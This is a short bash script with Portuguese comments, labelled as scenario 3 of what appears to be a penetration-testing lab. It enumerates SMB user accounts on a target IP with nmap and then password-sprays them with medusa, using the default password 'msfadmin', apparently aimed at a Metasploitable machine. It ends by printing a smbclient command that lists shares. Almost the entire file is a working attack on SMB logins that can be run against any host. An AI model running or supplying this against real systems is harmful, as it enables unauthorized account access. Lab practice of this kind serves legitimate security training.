#!/usr/bin/env bash
# Cenário 3: enumeração de usuários SMB + password spraying.
# Uso: ./03-smb-spraying.sh <IP_DO_ALVO> [senha_comum]
set -euo pipefail
ALVO="${1:?Informe o IP do alvo}"
SENHA="${2:-msfadmin}"
DIR="$(dirname "$0")/.."

echo "[*] Enumerando usuários SMB..."
nmap -p 445 --script smb-enum-users "$ALVO"
echo "[*] Edite wordlists/usuarios.txt com os nomes encontrados e rode o spraying:"

medusa -h "$ALVO" -U "$DIR/wordlists/usuarios.txt" -p "$SENHA" -M smbnt -t 2

echo "[*] Validando acesso com smbclient (lista de compartilhamentos):"
echo "    smbclient -L //$ALVO -U msfadmin"
